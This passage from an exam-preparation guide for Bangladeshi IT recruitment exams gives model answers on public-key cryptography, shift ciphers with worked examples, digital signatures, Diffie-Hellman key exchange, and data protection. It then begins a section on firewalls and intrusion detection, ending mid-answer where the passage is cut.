## 25. Difference between private key and public key. *[BCC CA Monitoring System Project 2021 CMPCT 829 (ET: N/A)]*

Answer:

    | Point | Private Key | Public Key |
    |---|---|---|
    | Distribution | Kept absolutely secret by the owner | Distributed openly to anyone |
    | Who holds it | Only the owner | Everyone |
    | Used to | Decrypt received messages, and CREATE digital signatures | Encrypt messages to the owner, and VERIFY the owner's signatures |
    | If exposed | Total compromise — security is lost | No harm — it is meant to be public |
    | Storage | In a secure keystore, HSM or smart card | In a certificate, directory or website |
    | Generated | As a mathematically linked pair, together | As a mathematically linked pair, together |
    | Also called | Secret key | — |

    Rules to remember
    - Encrypt with the RECEIVER'S PUBLIC key → decrypt with the RECEIVER'S PRIVATE key. (Confidentiality)
    - Sign with the SENDER'S PRIVATE key → verify with the SENDER'S PUBLIC key. (Authentication)

    - Note the direction reverses between encryption and signing, which is the point students most often confuse.
    - The pair is generated together and is mathematically linked, but deriving the private key from the public key is computationally infeasible — that is the entire basis of public-key cryptography.

   কোন চাবি কোন কাজে
   ![The public and private key pair of asymmetric encryption contrasted with a single symmetric key](images/symmetric-vs-asymmetric-gfg.webp)

   ***Public key** সবার জন্য উন্মুক্ত — এটি দিয়ে বার্তা এনক্রিপ্ট করা হয় বা স্বাক্ষর যাচাই করা হয়। **Private key** কেবল মালিকের কাছে থাকে — এটি দিয়ে বার্তা ডিক্রিপ্ট করা হয় বা স্বাক্ষর তৈরি করা হয়। দুটি গাণিতিকভাবে জোড়া, কিন্তু একটি থেকে অন্যটি বের করা বাস্তবে অসম্ভব। (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

## 26. The Caesar Cipher is a type of shift cipher. Shift Ciphers work by using the modulo operator to encrypt and decrypt messages. The Shift Cipher has a key K, which is an integer from 0 to 25. How to Encrypt, How to decrypt. *[Janata Bank Ltd Senior Officer ( Assistant Network Engineer) 2020 CMPCT 1009-1010 (ET: N/A)]*

Answer: The Caesar cipher replaces each letter by another letter a fixed number of positions along the alphabet, wrapping around at Z.

    Letter-to-number mapping
    - `A = 0, B = 1, C = 2, ... Z = 25`

    Encryption formula
    ```
    C = (P + K) mod 26
    ```
    - `P` is the numeric value of the plaintext letter, `K` is the key, `C` is the numeric value of the ciphertext letter.

    Decryption formula
    ```
    P = (C − K + 26) mod 26
    ```
    - Adding 26 before the modulo keeps the result non-negative in languages where `%` can return a negative value.

    Worked example — encrypt `HELLO` with `K = 3`

    | Letter | P | (P + 3) mod 26 | C | Cipher letter |
    |---|---|---|---|---|
    | H | 7 | 10 | 10 | K |
    | E | 4 | 7 | 7 | H |
    | L | 11 | 14 | 14 | O |
    | L | 11 | 14 | 14 | O |
    | O | 14 | 17 | 17 | R |

    - Ciphertext: KHOOR

    Decrypting `KHOOR` with `K = 3`

    | Letter | C | (C − 3 + 26) mod 26 | P | Plain letter |
    |---|---|---|---|---|
    | K | 10 | 7 | 7 | H |
    | H | 7 | 4 | 4 | E |
    | O | 14 | 11 | 11 | L |
    | O | 14 | 11 | 11 | L |
    | R | 17 | 14 | 14 | O |

    - Plaintext: HELLO ✓

    Wrap-around example
    - `Z` with `K = 3`: `(25 + 3) mod 26 = 28 mod 26 = 2` → `C`. The `mod 26` is what makes the alphabet circular.

    Weakness
    - Only 25 possible keys, so it is broken instantly by brute force. It is also trivially broken by frequency analysis, since the letter distribution of the plaintext is preserved. It has no practical security value today and is taught only to illustrate substitution.

   A shift cipher, drawn
   ![The Caesar cipher: each letter of the plaintext is replaced by the letter a fixed number of positions further along the alphabet, wrapping round at the end](images/caesar-cipher-gfg.png)

   *The Caesar cipher is the simplest substitution cipher: `C = (P + k) mod 26` to encrypt, `P = (C − k) mod 26` to decrypt, where `k` is the shift. With only 25 possible keys it falls instantly to brute force, and even without that it preserves letter frequencies, so frequency analysis breaks it. It survives in exams as the cleanest illustration of what a key does. (Diagram: GeeksforGeeks, "Caesar Cipher in Cryptography".)*

## 27. Public key cryptography কীভাবে কাজ করে? *[BPSC Assistant Maintenance Engineer (CSE) 2020 CMPCT 1020 (ET: N/A)]*

Answer: Public key cryptography works by giving every user a mathematically linked PAIR of keys, where what one key does only the other can undo.

    Key generation
    - Large prime numbers or elliptic curve points are used to generate a public key and a private key together.
    - Deriving the private key from the public key is computationally infeasible — this asymmetry is the entire foundation.

    For confidentiality
    ```
    1. The sender fetches the RECEIVER'S PUBLIC KEY
          Sender  <---- public key ----  public directory / certificate

    2. The sender encrypts with that public key
          plaintext --[ encrypt with receiver's PUBLIC key ]--> ciphertext

    3. The ciphertext travels over the open network
          anyone who copies it sees only unreadable bytes

    4. Only the receiver can open it
          ciphertext --[ decrypt with receiver's PRIVATE key ]--> plaintext

    The key pair:
      PUBLIC key  - published to everyone, used to LOCK
      PRIVATE key - never leaves the owner, used to UNLOCK
      Knowing the public key does not reveal the private key, because
      recovering it would require factoring a very large number (RSA) or
      solving the discrete logarithm problem (ECC).
    ```
    - Anyone can encrypt to the receiver, but only the receiver can read it.

    For authentication — digital signature
    - The sender hashes the message and encrypts the digest with their PRIVATE key.
    - The receiver decrypts it with the sender's PUBLIC key and compares it with a freshly computed hash.
    - A match proves the sender's identity and that the message is unaltered.

    Why it is secure
    - It relies on mathematical problems that are easy in one direction and hard in reverse: factoring large primes (RSA), the discrete logarithm problem (Diffie-Hellman), or the elliptic curve discrete logarithm problem (ECC).

    Practical use
    - HTTPS/TLS, SSH, PGP email, digital certificates, code signing, blockchain wallets.
    - Because it is slow, it is used only to exchange a symmetric session key or to sign a small hash, never to encrypt bulk data directly.

   কীভাবে কাজ করে
   ![Public key cryptography: the sender encrypts with the receiver's public key and only the receiver's private key can decrypt](images/public-key-encryption-gfg.jpg)

   *প্রত্যেক ব্যবহারকারীর দুটি গাণিতিকভাবে সম্পর্কিত চাবি থাকে। প্রেরক গ্রহীতার **public key** দিয়ে বার্তা এনক্রিপ্ট করেন; কেবল গ্রহীতার **private key** সেটি খুলতে পারে। উল্টোদিকে, প্রেরক নিজের private key দিয়ে স্বাক্ষর করলে যে কেউ তাঁর public key দিয়ে যাচাই করতে পারে — এতে প্রমাণ হয় বার্তাটি তাঁরই পাঠানো। (Diagram: GeeksforGeeks, "Public Key Encryption".)*

## 28. (গ) Plain Text and Cipher Text-এর মধ্যে মূল পার্থক্য কী? লিখুন। *[16th NTRCA Lecturer (ICT) (CSE): 2019 CMPCT 1069 (ET: N/A)]*

    Answer: (Answered in English, as required for IT topics.) The fundamental difference is **readability**: plaintext can be understood by anyone who sees it; ciphertext cannot be understood without the key.

| Point | Plaintext | Ciphertext |
|---|---|---|
| Definition | the original, unencrypted message | the encrypted, scrambled message |
| Readable? | **Yes**, by anyone | **No**, only after decryption |
| Position in the process | before encryption, and after decryption | after encryption, and before decryption |
| Needs a key to understand | no | **yes** |
| Safe to send over a public network | **no** | **yes** |
| Form | normal text, numbers, a file | an apparently random sequence of bytes |
| Appearance | meaningful, follows the patterns of a language | no pattern; letter frequencies look uniform |
| Produced by | the user or the application | the encryption algorithm |
| Example | `Account balance is 50000` | `X8#kL2p@9mQ!vZ` |

    The relationship
    ```
    Plaintext --[ Encryption + Key ]--> Ciphertext --[ Decryption + Key ]--> Plaintext
      readable                           unreadable                          readable
    ```

    Two further points worth adding
    - **Plaintext does not mean "text".** A photograph, a video or a database file is "plaintext" to a cryptographer — it simply means the data in its original, usable form.
    - **Good ciphertext should look random.** If the ciphertext still shows the patterns of the original — repeated blocks, visible structure — the cipher or the mode is weak. This is exactly why the ECB block mode is avoided: encrypting an image with ECB leaves the picture faintly visible in the ciphertext.

    The security principle behind the distinction
    - Sensitive data should exist as **plaintext only inside the trusted endpoint that is authorised to process it**. Everywhere else — on the network, on disk, in backups, in log files — it should exist as **ciphertext**.

    Points to note
    - Related terms: the **key** is the secret input; the **cipher** is the algorithm; **cryptanalysis** is the attempt to recover plaintext without the key.
    - A **known-plaintext attack** is one where the attacker already has some plaintext and its matching ciphertext and uses the pair to attack the key — which is why a cipher must stay secure even then.

## 29. (ক) Data encryption বলতে কী বোঝায়? বহুল ব্যবহৃত কয়েকটি encryption পদ্ধতির নাম লিখুন। *[16th NTRCA Lecturer (ICT) (ICT): 2019 CMPCT 1095 (ET: N/A)]*

Answer:

    (a) Data encryption
    - The process of converting readable data into an unreadable coded form using a mathematical algorithm and a key, so that only authorised parties holding the correct key can read it.
    - Its purpose is to protect confidentiality of data both in transit (moving over a network) and at rest (stored on disk or in a database).

    (b) Widely used encryption methods

    Symmetric key algorithms
    - AES (Advanced Encryption Standard) — the current global standard. 128-bit blocks with 128/192/256-bit keys.
    - DES (Data Encryption Standard) — the 1977 standard, now broken due to its 56-bit key.
    - 3DES (Triple DES) — DES applied three times; deprecated.
    - Blowfish and Twofish — free, well-regarded alternatives.
    - RC4 — a stream cipher, now removed from TLS as insecure.

    Asymmetric key algorithms
    - RSA — the most widely used public key algorithm, based on prime factorisation.
    - ECC (Elliptic Curve Cryptography) — the same security as RSA with much smaller keys, used on mobile devices.
    - Diffie-Hellman — key exchange only.
    - DSA / ECDSA — digital signatures only.

    Hash functions (one-way, keyless)
    - SHA-256, SHA-512 — secure and standard.
    - MD5, SHA-1 — broken, no longer acceptable for security.
    - bcrypt, Argon2 — deliberately slow, designed for password storage.

    - Practical note: real systems use hybrid encryption — RSA or ECDH to exchange a key, then AES to protect the data.

   পদ্ধতিগুলো কোথায় বসে
   ![Symmetric and asymmetric encryption shown together with how their keys are used](images/symmetric-vs-asymmetric-gfg.webp)

   ***Data encryption** মানে পাঠযোগ্য তথ্যকে (plaintext) এমন রূপে (ciphertext) বদলে দেওয়া যা চাবি ছাড়া বোঝা যায় না। বহুল ব্যবহৃত পদ্ধতি — **symmetric**: AES, DES, 3DES, Blowfish; **asymmetric**: RSA, ECC, Diffie–Hellman; এবং **hashing** (এক-মুখী): SHA-256, MD5। (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

## 30. What is public key encryption? Explain digital signature with example. *[ICT Ministry Assistant Programmer 2017 CMPCT 1238-1239 (ET: N/A)]*

Answer:

    (a) Public key encryption
    - An encryption scheme using a mathematically linked key pair: a PUBLIC key distributed openly and a PRIVATE key kept secret.
    - A message encrypted with the receiver's public key can be decrypted only by the receiver's private key, so no secret has to be shared in advance.
    - Algorithms: RSA, ECC, Diffie-Hellman, DSA.

    (b) Digital signature
    - An electronic mechanism that proves who created a message and that it has not been altered. It uses the key pair in the REVERSE direction from encryption — sign with the private key, verify with the public key.

    ![Creating and verifying a digital signature: the document is hashed into a digest, the digest is encrypted with the sender's private key to produce the signature, and the receiver decrypts it with the sender's public key and compares it against a freshly computed hash of the received document](images/digital-signature-gfg.webp)

    *Only the digest is signed, not the whole document — that is why signing a 100 MB file is as fast as signing a one-line message. (Diagram: GeeksforGeeks, "Digital Signatures and Certificates".)*

    Example — a bank loan approval letter
    - The branch manager writes the approval letter and signs it digitally with his private key.
    - The head office receives the letter plus the signature.
    - It hashes the received letter and separately decrypts the signature with the manager's public key.
    - If both digests match, head office knows (a) the letter really came from that manager, (b) not a word has been changed, and (c) the manager cannot later deny sending it.
    - If even one character of the letter were altered in transit, the two digests would differ completely (the avalanche effect) and the signature would fail.

    Three guarantees provided
    - Authentication — only the holder of the private key could have produced the signature.
    - Integrity — any change to the document breaks the match.
    - Non-repudiation — the sender cannot deny having signed it.

## 31. b) What is a digital signature? And why is that important? *[Ministry of Finance Programmer 2013 CMPCT 1272 (ET: N/A)]*

Answer: A digital signature is a cryptographic value attached to a digital document that proves who created it and that it has not been altered since. It is created by hashing the document and encrypting that hash with the signer's PRIVATE key.

    How it works in brief
    - Sign: `Signature = Encrypt(Hash(document), sender's private key)`
    - Verify: decrypt the signature with the sender's public key to recover the hash, independently hash the received document, and compare. A match confirms validity.

    Why it is important

    - Authentication — it proves the identity of the sender. Only the holder of the private key could have produced that signature.
    - Integrity — any change to the document, even a single character, breaks the hash match, so tampering is immediately detected.
    - Non-repudiation — the signer cannot later deny having signed, because nobody else holds the private key. This is the property a handwritten signature is supposed to provide, and it is what makes digital contracts enforceable.
    - Legal validity — recognised by law. In Bangladesh, digital signatures are legally valid under the ICT Act 2006, with licensed Certifying Authorities issuing certificates under the Controller of Certifying Authorities (CCA).
    - Efficiency — documents are signed and transmitted in seconds, removing courier time, printing and physical storage.
    - Cost saving — no paper, no postage, no physical archive.

    Where it is used
    - SSL/TLS certificates that secure every HTTPS website, signed software updates (so malware cannot pose as a legitimate update), e-tendering and e-GP, income tax and VAT returns, banking instructions, and blockchain transactions.

    - Important distinction: a digital signature is cryptographic and verifiable; a scanned image of a handwritten signature (an "electronic signature") is neither — it can be copied and pasted onto any document.

   What a digital signature proves
   ![The digital signature process: the sender hashes the message and encrypts the hash with their private key; the receiver decrypts it with the sender's public key and compares it against a freshly computed hash](images/digital-signature-gfg.webp)

   *It proves three things at once. **Authentication** — only the holder of the private key could have produced it. **Integrity** — if one byte of the message changed, the fresh hash will not match. **Non-repudiation** — the sender cannot later deny signing, because nobody else has the key. That is why it has legal standing for contracts, tenders, e-filing and software distribution. (Diagram: GeeksforGeeks, "Digital Signatures".)*

## 32. Write difference between symmetric and asymmetric cryptography. *[Bangladesh Hi-Tech Park Authority (BHTPA) Assistant Programmer 01.10.2019 (ET: BUET)]*

Answer: In `symmetric cryptography` the **same secret key** both locks (encrypts) and unlocks (decrypts) the data. In `asymmetric cryptography` each user has a **key pair**: a `public key` that anyone may know and a `private key` that only the owner keeps. What one key locks, only the other key can unlock.

![Symmetric encryption uses one shared secret key for both encryption and decryption; asymmetric encryption uses the receiver's public key to encrypt and the matching private key to decrypt](images/symmetric-vs-asymmetric-gfg.webp)

*One shared key (symmetric) against a public/private key pair (asymmetric).*

| Point | Symmetric | Asymmetric |
|---|---|---|
| Number of keys | One shared secret key | Two keys: public + private |
| Key sharing | The secret key must be sent safely to the other side — the big problem | The public key can be shared openly; the private key never leaves its owner |
| Speed | Very fast | Slow (heavy mathematics) |
| Best for | Encrypting large amounts of data | Small data: exchanging keys, digital signatures |
| Typical key length | 128 or 256 bits | 2048 bits or more (RSA) |
| Ciphertext size | Same as or a little larger than the plaintext | Usually larger than the plaintext |
| Security services | Confidentiality | Confidentiality, authentication and non-repudiation (digital signatures) |
| Examples | AES, DES, 3DES, RC4, Blowfish | RSA, ECC, Diffie-Hellman, ElGamal, DSA |

A simple picture
```
   Symmetric :  Alice --[ key K ]--> ciphertext --[ same key K ]--> Bob

   Asymmetric:  Alice --[ Bob's PUBLIC key ]--> ciphertext --[ Bob's PRIVATE key ]--> Bob
```

Points to note
- Real systems use **both**. In HTTPS, asymmetric cryptography is used once to exchange a fresh symmetric key safely, then fast symmetric encryption (AES) protects all the actual data.
- With n people, symmetric cryptography needs n(n-1)/2 secret keys (one per pair), while asymmetric needs only n key pairs. This is why asymmetric scales better for key distribution.

## 33. i. For securing a bank's sensitive customer data, what is the fundamental difference in the specific technologies used to protect "Data in Transit versus "Data at Rest? *[Combined Bank Assistant Engineer (IT) / AME 08.05.2026]*

ii. What defines a "Zero-Day" vulnerability, and why do traditional signature-based antivirus solutions fail to protect a bank's servers against them?

Answer: (i) Data in transit is protected by encrypting the network connection (mainly `TLS`/`HTTPS`, plus `VPN`/`IPsec`), while data at rest is protected by encrypting the storage itself (for example `AES-256` disk, database `TDE` or file encryption with keys kept in an `HSM`/KMS). (ii) A zero-day vulnerability is a security flaw that the vendor does not yet know about, so no patch exists; signature-based antivirus fails because it can only catch threats whose signature is already in its database, and a zero-day exploit has no known signature.

(i) Data in transit vs data at rest
- Data in transit: data moving over a network. Example: a customer's login and fund-transfer request going from the mobile app to the bank server, or data moving between two data centres.
- Data at rest: data stored and not moving. Example: customer records in the core banking database, backups on tape, files on a server disk.
- The threat is different, so the technology is different. In transit, the risk is someone listening on the line (sniffing, Man-in-the-Middle). At rest, the risk is someone stealing the disk, the backup or the database file.

| Point | Data in transit | Data at rest |
|---|---|---|
| Where the data is | Moving on a network | Stored on disk, database, backup |
| Main threat | Sniffing, Man-in-the-Middle, session hijack | Stolen disk/laptop, stolen backup, insider copy |
| Main technology | `TLS 1.2/1.3` (`HTTPS`), `VPN` (`IPsec`, SSL VPN), `SSH`/`SFTP` | `AES-256` full-disk encryption, database `TDE` (Transparent Data Encryption), column/file encryption |
| Keys | Session keys made fresh for each connection (key exchange with RSA/ECDHE) | Long-life keys kept in an `HSM` or key management system |
| Extra checks | Digital certificates, certificate pinning, message integrity (MAC) | Access control, key rotation, secure backup |

- Simple rule: encrypting one does not protect the other. A bank must do both.

(ii) Zero-day vulnerability
- A zero-day is a hole in software, hardware or firmware that the vendor does not know about yet. The vendor has had "zero days" to fix it.
- A zero-day exploit is the attack code that uses this hole. It is very dangerous because no patch exists when it is used.

Why signature-based antivirus fails
- A signature is a known pattern (for example a hash or byte string) taken from malware that was already found and analysed.
- The antivirus compares every file with its list of signatures. If there is no match, the file is treated as clean.
- A zero-day attack is new, so its signature is not in the list yet. The antivirus simply does not recognise it.
- Attackers also change (obfuscate, pack, encrypt) their code so that it does not match old signatures.
- Some attacks are fileless: they run only in memory, so there is no file to scan.

How a bank protects its servers instead
- Behaviour-based detection (EDR/XDR): watch what a program does (strange privilege escalation, mass file encryption) rather than what it looks like.
- Fast patching once a fix is released, plus virtual patching with an IPS/WAF.
- Network segmentation and least privilege, so one hacked server cannot reach everything.
- Application whitelisting, sandboxing of attachments, and 24x7 SOC monitoring with a SIEM.

Points to note
- `TLS` protects data only while it travels; once stored, it needs at-rest encryption.
- Antivirus signatures work well for known malware but are reactive; zero-days need proactive (behaviour and anomaly) defence.

## 34. Encrypt the message "THIS IS A" using a shift cipher with a key of 20. Ignore the space between words. Decrypt the message to get the original plaintext. *[Janata Bank Ltd. Assistant Network Engineer (SO) 2020 (ET: N/A)]*

Answer: Ciphertext = NBCMCMU. Decrypting NBCMCMU with the same key 20 gives back THISISA ("THIS IS A").

Formulas
```
Letters as numbers: A = 0, B = 1, ..., Z = 25
Encryption: C = (P + K) mod 26
Decryption: P = (C - K) mod 26        (add 26 if the result is negative)
Key K = 20
```

Plaintext without spaces: THISISA

Encryption
| Plain | P | P + 20 | (P + 20) mod 26 | Cipher |
|---|---|---|---|---|
| T | 19 | 39 | 13 | N |
| H | 7 | 27 | 1 | B |
| I | 8 | 28 | 2 | C |
| S | 18 | 38 | 12 | M |
| I | 8 | 28 | 2 | C |
| S | 18 | 38 | 12 | M |
| A | 0 | 20 | 20 | U |

Ciphertext: NBCMCMU

Decryption
| Cipher | C | C - 20 | (C - 20) mod 26 | Plain |
|---|---|---|---|---|
| N | 13 | -7 | 19 | T |
| B | 1 | -19 | 7 | H |
| C | 2 | -18 | 8 | I |
| M | 12 | -8 | 18 | S |
| C | 2 | -18 | 8 | I |
| M | 12 | -8 | 18 | S |
| U | 20 | 0 | 0 | A |

Plaintext: THISISA, read as "THIS IS A".

Check: -7 mod 26 = -7 + 26 = 19, which is T. Every negative value is fixed the same way.

Final answer: Encrypted text = NBCMCMU; decrypted text = THISISA.

Points to note
- Shifting by 20 forward is the same as shifting by 6 backward (20 = 26 - 6). So decryption with key 20 equals encryption with key 6.
- The same letter always gives the same cipher letter (I -> C, S -> M). This pattern is why shift ciphers are easy to break.
- Only 25 useful keys exist, so a brute-force attack tries them all in seconds.

## 35. 10(c) Explain how “Diffie Hellman Key Exchange” establishes a shared secret. *[47th BCS Computer Science (971) (ET: BPSC)]*

Answer: In Diffie-Hellman key exchange, two people agree on public numbers `p` (a large prime) and `g` (a generator). Each one picks a private number, sends only `g^private mod p` to the other, and then raises the received value to their own private number. Both get the same value `g^(ab) mod p`, which becomes the shared secret key. The private numbers never travel on the network.

Steps

```text
Public (everyone can see):  prime p,  generator g

Alice                                         Bob
picks secret a                                picks secret b
A = g^a mod p   ------------- A -------------->
                <------------ B ---------------  B = g^b mod p
K = B^a mod p                                 K = A^b mod p
       both get  K = g^(a*b) mod p  (the shared secret)
```

Why both get the same key
- Alice computes `B^a = (g^b)^a = g^(ab) mod p`.
- Bob computes `A^b = (g^a)^b = g^(ab) mod p`.
- Same value, because `(g^b)^a = (g^a)^b`.

Worked example (small numbers)
- Public: `p = 23`, `g = 5`.
- Alice picks `a = 6`: `A = 5^6 mod 23 = 15625 mod 23 = 8`. She sends `8`.
- Bob picks `b = 15`: `B = 5^15 mod 23 = 19`. He sends `19`.
- Alice: `K = 19^6 mod 23 = 2`.
- Bob: `K = 8^15 mod 23 = 2`.
- Final answer: shared secret `K = 2`.

Why an eavesdropper cannot find the key
- The attacker sees `p`, `g`, `A` and `B`.
- To get the key, she must find `a` from `A = g^a mod p`. This is the `discrete logarithm problem`. For a very large `p` (2048 bits or more) it is practically impossible to solve.

Points to note
- Diffie-Hellman only agrees on a key. It does not encrypt the message itself. The shared key is then used by a symmetric cipher such as `AES`.
- Plain Diffie-Hellman has no authentication, so it is open to a man-in-the-middle attack. Real protocols (TLS, IPsec) sign the exchange with certificates or digital signatures.
- Small numbers like 23 are only for learning. Real systems use 2048-bit primes or the elliptic-curve version (`ECDH`).

## 36. 7 (b) Explain the example of public key and private key encryption. State the application of each in daily life. 5 marks *[Ministry of Food Network/Website Manager 30.11.2022 (ET: BPSC)]*

Answer: Public key (asymmetric) encryption uses a pair of keys: the public key, which anyone may have, locks (encrypts) the data, and only the matching private key, kept secret by the owner, can unlock (decrypt) it. The private key can also be used to sign data, and anyone can check the signature with the public key. Daily-life uses: HTTPS websites, secure email, mobile banking apps, digital signatures, SSH logins and WhatsApp messages.

How the two keys work
- The two keys are made together as a pair (for example by `RSA` or `ECC`). They are linked by maths, but the private key cannot be worked out from the public key.
- Data locked with one key can only be opened with the other key of the same pair.
- `Public key`: shared openly (on a website certificate, in an email directory).
- `Private key`: never shared; kept only by its owner.

Example 1: keeping a message secret (encryption)

```
Alice                                         Bob (owns the key pair)
"Pay 500"  --encrypt with Bob's PUBLIC key-->  X9#kq!...  --decrypt with Bob's PRIVATE key-->  "Pay 500"
```

- Anyone can send Bob a secret message, because his public key is open to all.
- An attacker who catches `X9#kq!...` cannot read it, because only Bob has the private key.

Example 2: proving who sent it (digital signature)

```
Bob signs a hash of the file with his PRIVATE key  -->  signature
Anyone checks the signature with Bob's PUBLIC key  -->  valid = it really came from Bob and was not changed
```

Applications in daily life

| Use | Public key does | Private key does |
|---|---|---|
| HTTPS (padlock in the browser) | The browser uses the site's public key from its certificate to set up a secret session key | The website server proves its identity and completes the key exchange |
| Online and mobile banking | The app checks the bank server's certificate | The bank signs and decrypts sensitive data |
| Secure email (PGP, S/MIME) | The sender encrypts mail for the receiver | The receiver decrypts it; the sender signs it |
| Digital signature on e-documents (e-Tender, e-Return) | Anyone verifies the signature | The signer signs the document |
| SSH login to a server | The server stores the user's public key | The user proves identity without a password |
| WhatsApp / Signal end-to-end chat | Used to agree a shared key with the other phone | Stays only on the user's phone |
| Cryptocurrency wallet | The wallet address comes from it; others verify payments | Signs (authorizes) each payment |

Points to note
- Public key = for encrypting to someone and for verifying their signature. Private key = for decrypting and for signing.
- Public key encryption is slow, so in practice (for example HTTPS) it is used only to exchange a short symmetric key; the bulk data is then encrypted with fast symmetric encryption like AES.

## 37. 6. (a) সিমেট্ৰিক কী তে কয় ধরনের কী আছে? এসিমেট্রিক কী ব্যবহার করে এলিস তার বন্ধু বব'কে চিঠি পাঠাবে। এক্ষেত্রে এলিস কোন কী ব্যবহার করে চিঠি Encrypt করবে এবং বব কোন কী ব্যবহার করে চিঠি Decrypt করবে? *[EGCB Sub-Assistant Engineer (ICT) 2022 (ET: BUET)]*

Answer: (Answered in English, as required for IT topics.) Symmetric key encryption has only one kind of key: a single secret key that both sides share. In asymmetric encryption, Alice encrypts the letter with Bob's public key, and Bob decrypts it with his own private key.

(a) Keys in symmetric encryption
- There is one key. It is called the secret key or shared key.
- The same key is used to encrypt and to decrypt.
- Alice and Bob must both have this key before they start, and they must keep it secret.
- Examples: AES, DES, 3DES.

(b) Keys in asymmetric encryption
- Each person has two keys that belong together: a public key and a private key.
- The public key can be given to everyone. The private key is kept only by its owner.
- What is encrypted with one key of the pair can be decrypted only with the other key.
- Example: RSA.

How Alice sends the letter to Bob

![Public key encryption: the sender encrypts with the receiver's public key and only the receiver's private key can decrypt the message](images/public-key-encryption-gfg.jpg)

*The letter is locked with Bob's public key and opened with Bob's private key.*
```
Step 1: Bob makes his key pair and gives his PUBLIC key to Alice.
Step 2: Alice encrypts the letter with Bob's PUBLIC key  -> ciphertext
Step 3: The ciphertext is sent through the network.
Step 4: Bob decrypts it with his own PRIVATE key         -> original letter
```

| Work | Who does it | Key used |
|---|---|---|
| Encrypt | Alice | Bob's public key |
| Decrypt | Bob | Bob's private key |

Why it is safe: a thief may copy the ciphertext and may also know Bob's public key. But the public key cannot open the letter. Only Bob's private key can, and only Bob has it.

| Point | Symmetric | Asymmetric |
|---|---|---|
| Number of keys | 1 shared secret key | 2 keys (public and private) for each person |
| Speed | Fast | Slow |
| Main problem | Sharing the key safely | More calculation |

Points to note
- Common mistake: Alice does not use her own keys to hide the letter. If she encrypts with her own private key, everybody can open it with her public key. That is the idea of a digital signature, not of secrecy.
- In real systems (such as HTTPS) both are used: asymmetric keys to agree on a secret key, then the fast symmetric key for the data.

# Firewalls & Network Defense (28)

## 1. Define Firewall. Explain its major functions and differentiate between Proxy Firewall and Next-Generation Firewall (NGFW). *[Combined Bank Assistant Engineer (IT) 28.11.2026 (ET: CTI)]*

   Answer: A `Firewall` is a network security device or software that monitors incoming and outgoing network traffic and decides whether to allow or block it based on defined security rules. It acts as a barrier between a trusted internal network and the untrusted internet.

   ![Firewall sitting between an untrusted external network and a trusted internal network filtering traffic](images/firewall-gfg.webp)

   *A firewall filters traffic between an external network and a private LAN. (Diagram: GeeksforGeeks, "Introduction of Firewall".)*

   Major Functions of a Firewall
   - **Packet Filtering:** Checks source/destination IP addresses, port numbers, and protocols against security rules.
   - **Stateful Inspection:** Tracks active connections so only replies to valid outgoing requests are allowed back in.
   - **Network Address Translation (NAT) & Logging:** Hides internal private IPs and records blocked/allowed traffic for security audits.

   Proxy Firewall vs Next-Generation Firewall (NGFW)

   | Feature | Proxy Firewall (Application Gateway) | Next-Generation Firewall (NGFW) |
   |---|---|---|
   | OSI Layer | Mainly Application Layer (Layer 7) | Layers 3 to 7 (Network to Application) |
   | How it handles traffic | Breaks the connection; acts as a middleman on behalf of the client | Inspects traffic directly at high speed using Deep Packet Inspection (DPI) |
   | Threat Detection | Basic application-command filtering (HTTP/FTP) | Built-in `IPS`, malware/sandbox inspection, and SSL/TLS decryption |
   | App & User Awareness | Limited to specific proxy protocols | Identifies exact apps (e.g., Skype, Tor) and links rules to Active Directory users |
   | Performance | Higher latency due to connection splitting | High throughput designed for modern enterprise networks |

## 2. Differentiate between a Firewall, an Intrusion Detection System (IDS), and an Intrusion Prevention System (IPS). *[Combined Bank Assistant Network Engineer 16-10-2026], [47th BCS Computer Science (971) (ET: BPSC)]*

    Answer: A Firewall controls and filters network traffic based on predefined IP and port rules, an IDS passively monitors and alerts on suspicious traffic, and an IPS actively inspects inline traffic to detect and block threats in real time.

    | Feature | Firewall | Intrusion Detection System (IDS) | Intrusion Prevention System (IPS) |
    |---|---|---|---|
    | Primary Function | Inspects packet headers and permits/denies traffic by rules | Passively monitors traffic and alerts administrators of attacks | Actively inspects packet payloads and blocks/drops malicious packets |
    | Network Placement | Inline at network perimeter or between subnet boundaries | Out-of-band / Promiscuous mode via SPAN/TAP port | Inline directly in the data transmission path |
    | Action Mechanism | Drops or accepts packets based on IP, port, protocol, and state | Read-only; generates log entries, alerts, and notifications | Inline enforcement; drops packets, resets TCP connections, blocks IPs |
    | Inspection Depth | Layer 3 and Layer 4 headers (Next-Gen firewalls inspect L7) | Deep Packet Inspection (DPI) looking for signatures/anomalies | Deep Packet Inspection (DPI) looking for signatures/anomalies |
    | Network Latency | Minimal processing latency | Zero impact on production network latency | Adds slight processing latency because traffic passes through it |
    | False Positives Impact | Legitimate traffic may be blocked by misconfigured ACL | Generates alert fatigue, but does not disrupt network traffic | Can accidentally drop legitimate traffic if falsely triggered |

   Three devices, three jobs
   ![A firewall controlling which traffic may cross between the internal network and the outside](images/firewall-gfg.webp)

   ***Firewall** — sits **inline**, decides what is allowed through, works from rules. **IDS** — sits **out of band** on a mirror port, watches traffic, raises an alert when it sees an attack signature or an anomaly; it does not block. **IPS** — sits **inline** like a firewall but with an IDS's detection engine, so it can **drop** the malicious packet itself. Firewall = policy, IDS = alarm, IPS = alarm that acts. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

   ![An intrusion detection system monitoring a copy of the network traffic and raising alerts when it matches an attack signature or an anomaly](images/ids-gfg.webp)

   *IDS types to name: **NIDS** (network-based, on a segment) and **HIDS** (host-based, on one machine); detection is by **signature** (known patterns) or by **anomaly** (deviation from a learned baseline). (Diagram: GeeksforGeeks, "Intrusion Detection System (IDS)".)*

## 3. As a cybersecurity analyst at a nuclear power plant, what IDS strategies and steps are required to prevent cyberattacks? *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer: A nuclear plant is Critical Information Infrastructure with an OT network controlling physical processes — a failure here is a physical hazard, not just data loss, so the IDS strategy is built around that.

   (a) IDS placement
   - NIDS at the IT/OT boundary, in the DMZ, and on each control-network segment, via a SPAN/TAP so it stays passive; HIDS on engineering workstations, HMIs and historian servers; protocol-aware IDS understanding Modbus, DNP3, IEC 61850, OPC-UA (a generic IT IDS can't read them); passive-only monitoring on the safety instrumented system — nothing active goes inline with a safety loop.

   (b) Detection methods
